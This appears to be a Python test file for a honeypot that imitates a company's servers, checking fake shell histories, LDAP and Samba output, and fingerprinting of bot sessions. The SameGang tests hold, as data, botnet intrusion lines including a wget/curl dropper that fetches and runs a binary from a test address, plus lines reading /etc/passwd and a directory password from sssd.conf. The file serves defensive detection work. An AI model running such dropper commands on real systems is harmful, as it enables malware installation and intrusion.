"""The six machines tell one story: what a history shows must work, and what is left must fit."""
import re
import unittest
from types import SimpleNamespace

from helper import COMPANY, say, sit
from room22.families import shape
from room22.room import Session

ROLES = ('gpu', 'files', 'web', 'db', 'corp', 'build')
SHELL = set('cd exit export history source alias unset set echo if for while do done then fi else read eval exec wait kill'.split())


class Histories(unittest.TestCase):
    def test_every_command_in_a_history_exists(self):
        """A visitor found "mysql" in the history of the cameras machine, and it was not installed."""
        seen = 0
        for role in ROLES:
            sh = sit(role)
            for path in sorted(p for p in sh.world.disk.nodes if p.endswith('/.bash_history')):
                for line in sh.world.disk.nodes[path].text(sh).split('\n'):
                    for part in re.split(r'\|\||&&|[|;]', line):
                        words = [w for w in part.split() if not re.match(r'\w+=', w) and w not in ('sudo', 'nohup', 'time') and w[0] != '-']
                        if words and words[0] not in SHELL and not words[0].startswith('./'):
                            seen += 1
                            self.assertTrue(say(sh, 'command -v ' + words[0]).strip(), '%s: %s in %s' % (role, words[0], path))
        self.assertGreater(seen, 40)

    def test_packages_own_them(self):
        for role, ask, want in (('gpu', 'dpkg -S /usr/bin/mysql', 'mariadb-client-10.3: /usr/bin/mysql\n'), ('corp', 'rpm -qf /usr/bin/smbstatus /usr/bin/testparm /usr/sbin/anacron', 'samba-4'),
                                ('corp', 'rpm -q nosuch samba', 'package nosuch is not installed\nsamba-4')):
            self.assertIn(want, say(sit(role), ask))

    def test_ubuntu_says_how_to_install_it(self):
        self.assertEqual(say(sit('gpu', tty=True), 'nmap'), "\nCommand 'nmap' not found, but can be installed with:\n\napt install nmap\n\n")


class Office(unittest.TestCase):
    def check(self, line, *parts, user='root', no=()):
        sh = sit('corp', user)
        out = say(sh, line)
        for p in parts:
            self.assertIn(p, out)
        for p in no:
            self.assertNotIn(p, out)
        self.assertEqual([d for k, d in sh.log if k in ('gap', 'unknown', 'bug')], [], line)
        return sh

    def test_directory(self):
        who = COMPANY.people[3]
        self.check('ldapsearch -x -b dc=borealine,dc=internal uid=' + who, '# filter: uid=%s\n# requesting: ALL\n' % who, 'dn: uid=%s,ou=people,dc=borealine,dc=internal\n' % who, '# numEntries: 1\n')
        self.check('ldapsearch -x -LLL "(&(objectClass=posixGroup)(!(cn=h*))(|(cn=finance)(cn=hr)))" cn', 'dn: cn=finance,ou=groups,', no=['cn=hr,', '#', 'memberUid'])
        self.check('ldapsearch -x -b dc=nosuch; echo "[$?]"', 'result: 32 No such object', '[32]')
        for bad in ('(uid=a', '((uid=a)', '()', '(' * 500):
            self.check("ldapsearch -x -LLL '%s=x'; echo \"[$?]\"" % bad, 'Bad search filter (-7)', '[249]')
        self.check('ldapsearch uid=x; ldapsearch -x -H ldap://198.18.0.1', 'No worthy mechs found', "Can't contact LDAP server (-1)")
        self.check('systemctl stop dirsrv@borealine; ldapsearch -x; echo "[$?]"', "Can't contact LDAP server (-1)", '[255]')

    def test_the_password_of_the_directory(self):
        """It stands in a file, so it has to work. And we see who used it."""
        sh = self.check('ldapsearch -x -LLL -D cn=reader,dc=borealine,dc=internal -w "$(grep authtok /etc/sssd/sssd.conf | cut -d" " -f3)" cn=reader dn', 'dn: cn=reader,')
        self.assertEqual([(d['to'], d['ok']) for k, d in sh.log if k == 'inside-login'], [('LDAP', True)])
        self.check('ldapsearch -x -D cn=admin,dc=borealine,dc=internal -w admin; echo "[$?]"', 'ldap_bind: Invalid credentials (49)', '[49]')

    def test_shares(self):
        self.check('testparm -s', 'Server role: ROLE_STANDALONE', '# Global parameters\n[global]\n', '\n[finance]\n\tpath = /srv/shares/finance\n\tread only = No\n')
        self.check('printf "[x]\\npath = /tmp\\nwritable = yes\\n" >> /etc/samba/smb.conf; testparm -s 2>/dev/null', '[x]\n\tpath = /tmp\n\tread only = No\n', no=['Loaded'])
        self.check('testparm -s /nope; echo "[$?]"', 'Error loading services.', '[1]')
        self.check('smbstatus', 'Samba version 4.19.4\nPID ', 'No locked files')
        self.check('smbstatus', 'smbstatus only works as root!\n', user='deploy')
        self.check('anacron -s; echo "[$?]"; sh /etc/cron.hourly/0anacron', '[0]\n', no=['not found'])

    def test_they_ask(self):
        """testparm waits for Enter, and ldapsearch -W for a password."""
        for line, question, answer, want in (('testparm', 'Press enter to see', '', '[finance]'), ('ldapsearch -x -W -D cn=admin,dc=borealine,dc=internal', 'Enter LDAP Password: ', 'x', 'Invalid credentials (49)')):
            sh = sit('corp', tty=True)
            app, out = None, []
            for _ in sh.pieces(line, ''):
                app, sh.app = app or sh.app, None
            self.assertIn(question, next(app).prompt)
            try:
                step = app.send(answer)
                while True:
                    out.append(step)
                    step = next(app)
            except StopIteration:
                pass
            self.assertIn(want, ''.join(out))


class SameGang(unittest.TestCase):
    LINES = ['start', 'enable', 'config terminal', 'system', 'linuxshell', 'su', 'sh', '>/tmp/.x&&cd /tmp;>/var/.x&&cd /var;/bin/busybox echo -e \'%s\'', "/bin/busybox wget;/bin/busybox echo -ne '%s'",
             '>/tmp/.x&&cd /tmp;>/var/.x&&cd /var;rm -rf i;wget http://198.18.0.%d:49761/i ||curl -O http://198.18.0.%d:49761/i;chmod 777 i;./i']

    def lines(self, word, n, more=()):
        return {*more, *(x % ((n, n) if x.count('%d') == 2 else word) if '%' in x else x for x in self.LINES)}

    def mark(self, lines, person=False):
        return Session.script(SimpleNamespace(lines=lines, visit=SimpleNamespace(person=person)))

    def test_one_program_with_a_secret_word(self):
        """Three addresses, each with its own word in hex. They "won" 1,050 times over each other."""
        a, b = self.lines(r'\x41\x4c\x51\x57\x47\x56', 7), self.lines(r'\x4a\x4b\x51\x5f\x47\x4e', 9, ['shell'])
        self.assertTrue(self.mark(a).startswith('script:'))
        self.assertEqual(self.mark(a), self.mark(b))
        self.assertNotEqual(self.mark(a), self.mark(self.lines(r'\x41\x4c\x51\x57\x47\x56', 7, ['cat /etc/passwd | grep -v nologin | sort'])))
        self.assertEqual(self.mark(a, person=True), '')
        self.assertEqual(self.mark({'ls', 'id', 'w', 'ps', 'uname -a', 'free', 'df -h', 'top', 'lscpu', 'last'}), '')       # everybody types these

    def test_hex_words(self):
        self.assertEqual(shape(r"echo -e '\x41\x4c\x51'"), shape(r"echo -e '\x4a\x4b\x5f\x47'"))
        self.assertNotEqual(shape(r"printf '\x41'"), shape(r"printf '\x4c'"))


if __name__ == '__main__':
    unittest.main()
